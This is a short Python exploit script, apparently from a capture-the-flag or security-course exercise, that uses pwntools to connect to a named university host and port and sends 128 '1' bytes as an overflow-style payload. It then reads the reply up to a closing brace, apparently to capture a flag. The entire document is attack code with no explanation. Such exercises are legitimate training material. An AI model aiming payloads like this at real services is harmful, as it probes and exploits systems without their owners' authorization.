from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25161

io = remote(HOST, PORT)

payload = b'1'*128

io.sendline(payload)

response = io.recvuntil('}')

print(response)